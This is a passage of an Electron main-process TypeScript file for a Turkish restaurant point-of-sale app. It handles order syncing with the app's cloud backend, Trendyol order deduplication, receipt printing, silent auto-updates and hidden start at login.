      const pastOrders = await loadJson<any[]>(storePaths.past_orders, []);
      pastOrders.unshift(order);
      if (pastOrders.length > 500) pastOrders.pop();
      saveJson(storePaths.past_orders, pastOrders);
      await axios.post(`${CLOUD_URL}/api/add_past_order`, order, { timeout: 4000 });
    } catch(e) {}
  })
  
  ipcMain.on('delete-past-order', async (_, index) => {
    try {
      const pastOrders = await loadJson<any[]>(storePaths.past_orders, []);
      if (index >= 0 && index < pastOrders.length) {
        pastOrders.splice(index, 1);
        saveJson(storePaths.past_orders, pastOrders);
      }
      await axios.post(`${CLOUD_URL}/api/delete_past_order`, { index }, { timeout: 4000 });
    } catch(e) {}
  }) 
  
  ipcMain.on('clear-past-orders', async () => {
    try {
      saveJson(storePaths.past_orders, []);
      await axios.post(`${CLOUD_URL}/api/clear_past_orders`, {}, { timeout: 4000 });
    } catch(e) {}
  }) 

  ipcMain.handle('update-price', async () => {
    return true
  })

  ipcMain.on('save-orders', async (_, newOrders) => {
    try {
      // Silinen TGO (Trendyol) siparişlerini tespit et ve blocklist'e ekle
      const newIds = new Set((newOrders as any[]).map((o: any) => String(o.id || o.orderNumber || o.order_id || '')));
      for (const o of activeOrders) {
        const oid = String(o.id || o.orderNumber || o.order_id || '');
        if (o.platform === 'trendyol' && oid && !newIds.has(oid)) {
          blockTrendyolOrder(oid, String(o.packageId || ''));
        }
      }
      await syncActiveOrdersWithCloud(newOrders)
    } catch(e: any) {
      console.error('save-orders error:', e.message)
    }
  })

  ipcMain.handle('merge-orders', async (_, payload: { orderIds?: string[]; customerNames?: string[]; customName?: string; tableEmoji?: string }) => {
    try {
      const res = await axios.post(`${CLOUD_URL}/api/merge_orders`, payload || {}, { timeout: 4000 });
      if (res.data && res.data.success && Array.isArray(res.data.orders)) {
        activeOrders = res.data.orders.filter((o: any) => o && (o.customer_name || o.customerName));
        saveJson(storePaths.orders, activeOrders);
        if (mainWindow && !mainWindow.isDestroyed()) {
          mainWindow.webContents.send('server-event', { action: 'orders_update', data: activeOrders });
        }
        broadcastToLocalClients(activeOrders);
        return { success: true, mergedOrder: res.data.mergedOrder, orders: activeOrders };
      }
      if (res.data && res.data.error) {
        return { success: false, error: res.data.error };
      }
    } catch (err: any) {
      if (err?.response?.status === 400 && err?.response?.data?.error) {
        return { success: false, error: err.response.data.error };
      }
      console.warn('[App1] merge-orders cloud unreachable, falling back to local merge:', err?.message || err);
    }
    const localRes = mergeSelectedOrdersInList(activeOrders, payload || {});
    if (!localRes.success) return localRes;
    activeOrders = localRes.orders;
    saveJson(storePaths.orders, activeOrders);
    if (mainWindow && !mainWindow.isDestroyed()) {
      mainWindow.webContents.send('server-event', { action: 'orders_update', data: activeOrders });
    }
    broadcastToLocalClients(activeOrders);
    return { ...localRes, offline: true };
  })



  ipcMain.on('print-receipt', async (_, data) => {
    const custName = data.customerName || data.customer_name || 'Bilinmiyor'
    const normalizedItems = (data.items || []).map((it: any) => ({
      ...it,
      quantity: Number(it.quantity ?? it.qty) || 1,
      price: Number(it.price) || 0
    }))
    const total = Number(data.totalAmount ?? data.total_amount ?? data.total) || 0
    const result = await printReceipt(
      custName,
      data.time || new Date().toLocaleTimeString('tr-TR', { hour: '2-digit', minute: '2-digit' }),
      normalizedItems,
      total,
      data.order_note || data.orderNote || "",
      data.createdBy || data.garson || "",
      data.groupMembers
    )
    if (result.ok) {
      sendLogToServer('success', `Adisyon yazdırıldı: ${custName} (${total} TL) [${result.printerName}]`)
    } else if (!result.skippedDuplicate) {
      const errText = result.error || 'Bilinmeyen hata'
      sendLogToServer('error', `Adisyon yazdırma hatası (${custName}): ${errText}${result.fallbackPdf ? ' (PDF kaydedildi)' : ''}`)
      if (mainWindow && !mainWindow.isDestroyed()) {
        mainWindow.webContents.send('server-event', {
          action: 'print_error',
          data: { customerName: custName, error: errText, fallbackPdf: result.fallbackPdf }
        })
      }
    }
  })

  ipcMain.on('send-update-to-phones', () => {})

  // --- Auto Updater ---
  autoUpdater.logger = console
  autoUpdater.autoDownload = true
  autoUpdater.autoInstallOnAppQuit = true

  autoUpdater.on('checking-for-update', () => {
    mainWindow?.webContents.send('updater-event', { action: 'checking' })
  })
  autoUpdater.on('update-available', (info) => {
    sendLogToServer('info', `Yeni versiyon bulundu (${info.version}). Arka planda indiriliyor...`)
    mainWindow?.webContents.send('updater-event', { action: 'update-available', data: info })
  })
  autoUpdater.on('update-not-available', (info) => {
    mainWindow?.webContents.send('updater-event', { action: 'update-not-available', data: info })
  })
  autoUpdater.on('error', (err) => {
    sendLogToServer('error', `Güncelleme hatası: ${err.message}`)
    mainWindow?.webContents.send('updater-event', { action: 'error', data: err.message })
  })
  autoUpdater.on('download-progress', (progressObj) => {
    mainWindow?.webContents.send('updater-event', { action: 'download-progress', data: progressObj })
  })
  autoUpdater.on('update-downloaded', (info) => {
    sendLogToServer('success', `Yeni versiyon (${info.version}) indirildi. Arka planda kuruluyor ve uygulama yeniden başlatılıyor...`)
    mainWindow?.webContents.send('updater-event', { action: 'update-downloaded', data: info })
    
    // 3 saniye sonra arka planda sessizce kur ve uygulamayı yeniden başlat
    setTimeout(() => {
      autoUpdater.quitAndInstall(true, true)
    }, 3000)
  })

  ipcMain.handle('check-for-updates', async () => {
    mainWindow?.webContents.send('updater-event', { action: 'checking' })

    if (!is.dev) {
      try {
        await autoUpdater.checkForUpdates()
      } catch (e: any) {
        mainWindow?.webContents.send('updater-event', { action: 'error', data: e.message })
      }
    } else {
      mainWindow?.webContents.send('updater-event', { action: 'update-not-available', data: { version: 'Geliştirme Ortamı' } })
    }
  })

  ipcMain.handle('download-update', async () => {
    if (!is.dev) {
      autoUpdater.downloadUpdate()
    }
  })

  ipcMain.handle('install-update', () => {
    if (!is.dev) {
      autoUpdater.quitAndInstall(true, true)
    }
  })

  ipcMain.on('dump-ocr-log', (_event, _text) => {
    try {
      sendLogToServer('warning', 'Trendyol OCR verisi alındı. (Artık masaüstüne kaydedilmiyor)');
      // Masaüstüne yazmayı iptal ettik
    } catch (e) {
      console.error('Log error', e)
    }
  })

  ipcMain.on('log-system-event', (_event, { message, type }) => {
    sendLogToServer(type || 'info', message)
  })

  ipcMain.on('exit-app', () => {
    sendLogToServer('warning', 'App1 (Kasa) Kullanıcı tarafından kapatıldı.')
    isQuitting = true
    app.quit()
  })

  // Windows Başlangıcında Otomatik Başlama (Arka Planda)
  try {
    if (!is.dev) {
      app.setLoginItemSettings({
        openAtLogin: true,
        openAsHidden: true,
        args: ['--hidden']
      })
    }
  } catch (e: any) {
    console.error('Failed to set login item settings:', e.message)
  }

  createWindow()

  // Global Kısayol: Ctrl+Alt+S (Öne Getir / Gizle)
  globalShortcut.register('CommandOrControl+Alt+S', () => {
    toggleMainWindow()
  })

  app.on('activate', function () {
    if (BrowserWindow.getAllWindows().length === 0) {
      createWindow()
    } else {
      showAndFocusMainWindow()
    }
  })
})

function showAndFocusMainWindow() {
  if (!mainWindow || mainWindow.isDestroyed()) return
  if (mainWindow.isMinimized()) mainWindow.restore()
  mainWindow.show()
  mainWindow.focus()
  mainWindow.setAlwaysOnTop(true)
  mainWindow.setAlwaysOnTop(false)
}

function toggleMainWindow() {
  if (!mainWindow || mainWindow.isDestroyed()) return
  if (mainWindow.isVisible() && !mainWindow.isMinimized()) {
    mainWindow.hide()
  } else {
    showAndFocusMainWindow()
  }
}

app.on('before-quit', () => {
  isQuitting = true
})

app.on('window-all-closed', () => {
  // Tamamen gizli mod: Arka planda çalışmaya devam etsin
})

app.on('will-quit', () => {
  globalShortcut.unregisterAll()
})

export async function addAndSyncOrder(newOrder: any) {
  try {
    // Always pull the latest active orders from cloud before checking duplicates or prepending
    await fetchCloudOrders();

    const newId = String(newOrder.id || '');
    const newPkgId = String(newOrder.packageId || '');
    const newOrderNum = String(newOrder.orderNumber || newOrder.order_id || '');

    const existingIdx = activeOrders.findIndex((o: any) => {
      const oId = String(o.id || '');
      const oPkgId = String(o.packageId || '');
      const oOrderNum = String(o.orderNumber || o.order_id || '');
      const oCust = String(o.customer_name || '');

      if (newId && (oId === newId || oPkgId === newId || oOrderNum === newId || oCust.includes(newId))) return true;
      if (newPkgId && (oId === newPkgId || oPkgId === newPkgId || oOrderNum === newPkgId || oCust.includes(newPkgId))) return true;
      if (newOrderNum && (oId === newOrderNum || oPkgId === newOrderNum || oOrderNum === newOrderNum || oCust.includes(newOrderNum))) return true;
      return false;
    });

    if (existingIdx >= 0) {
      const existing = activeOrders[existingIdx];
      const mapTgoStatus = (raw: string): string => {
        const s = String(raw || '').trim().toLowerCase();
        if (s === 'created') return 'waiting';
        if (s === 'approved' || s === 'picking' || s === 'preparing') return 'preparing';
        if (s === 'invoiced' || s === 'ready' || s === 'prepared') return 'prepared';
        if (s === 'shipped' || s === 'on_the_way' || s === 'yola_cikti') return 'yola_cikti';
        if (s === 'delivered') return 'delivered';
        if (s === 'cancelled' || s === 'canceled') return 'İptal';
        return raw || 'waiting';
      };
      const incRawSt = String(newOrder.packageStatus || newOrder.tgo_status || newOrder.trendyol_status || newOrder.status || '');
      const exRawSt = String(existing.packageStatus || existing.tgo_status || existing.trendyol_status || existing.status || '');
      if (newOrder.platform === 'trendyol' && isTgoDeliveredStatus(incRawSt)) {
        await archiveAndRemoveTgoOrders([existingIdx], newOrder.packageStatus || 'Delivered');
        return true;
      }
      const statusChanged = Boolean(incRawSt && incRawSt.toLowerCase() !== exRawSt.toLowerCase());
      const hasBetterDetails = newOrder.order_note && (!existing.order_note || existing.order_note.length < newOrder.order_note.length);
      if (statusChanged || hasBetterDetails || (existing.customer_name && existing.customer_name.includes('#'))) {
        const existingItems = Array.isArray(existing.items) ? existing.items : [];
        const incomingItems = Array.isArray(newOrder.items) ? newOrder.items : existingItems;
        const mergedItems = incomingItems.map((it: any, i: number) => {
          const prevIt = existingItems[i] && existingItems[i].name === it.name
            ? existingItems[i]
            : existingItems.find((e: any) => e && e.name === it.name && e.itemStatus);
          return prevIt && prevIt.itemStatus ? { ...it, itemStatus: prevIt.itemStatus } : it;
        });
        const nextStatus = newOrder.platform === 'trendyol' ? mapTgoStatus(incRawSt) : (newOrder.status || existing.status);
        activeOrders[existingIdx] = {
          ...existing,
          ...newOrder,
          items: mergedItems,
          status: nextStatus,
          packageStatus: newOrder.packageStatus || existing.packageStatus,
          tgo_status: newOrder.tgo_status || existing.tgo_status,
          trendyol_status: newOrder.trendyol_status || existing.trendyol_status,
          masa_no: existing.masa_no || newOrder.masa_no,
          time: existing.time || newOrder.time,
          updatedAt: new Date().toISOString()
        };
        saveJson(storePaths.orders, activeOrders);
        broadcastToLocalClients(activeOrders);
        if (mainWindow && !mainWindow.isDestroyed()) {
          mainWindow.webContents.send('server-event', { action: 'orders_update', data: activeOrders });
        }
        await axios.post(`${CLOUD_URL}/api/sync_orders`, activeOrders, {
          headers: { 'Authorization': `Bearer ${systemSettings.API_TOKEN}` }
        });
      }
      return true;
    }

    // Trendyol için özel kontrol: Yeni eklenecek sipariş Created durumunda değilse veya eskiyse ekleme
    if (newOrder.platform === 'trendyol') {
      const st = String(newOrder.packageStatus || newOrder.tgo_status || newOrder.status || '').toLowerCase();
      if (st && st !== 'created') {
        return false;
      }
      if (newOrder.packageCreationDate) {
        const d = new Date(typeof newOrder.packageCreationDate === 'number' ? newOrder.packageCreationDate : newOrder.packageCreationDate);
        if (!isNaN(d.getTime()) && (Date.now() - d.getTime()) > 2 * 60 * 60 * 1000) {
          return false;
        }
      }
    }

    activeOrders = [newOrder, ...activeOrders];
    saveJson(storePaths.orders, activeOrders);
    broadcastToLocalClients(activeOrders);
    // Ana ekrana da haber ver
    if (mainWindow && !mainWindow.isDestroyed()) {
      mainWindow.webContents.send('server-event', { action: 'orders_update', data: activeOrders });
      mainWindow.webContents.send('ocr-success', { message: 'Sipariş başarıyla ayrıştırıldı ve eklendi.' });
    }
    await axios.post(`${CLOUD_URL}/api/sync_orders`, activeOrders, {
      headers: { 'Authorization': `Bearer ${systemSettings.API_TOKEN}` }
    });
    return true;
  } catch (e: any) {
    console.error('addAndSyncOrder error:', e.message);
    return false;
  }
}



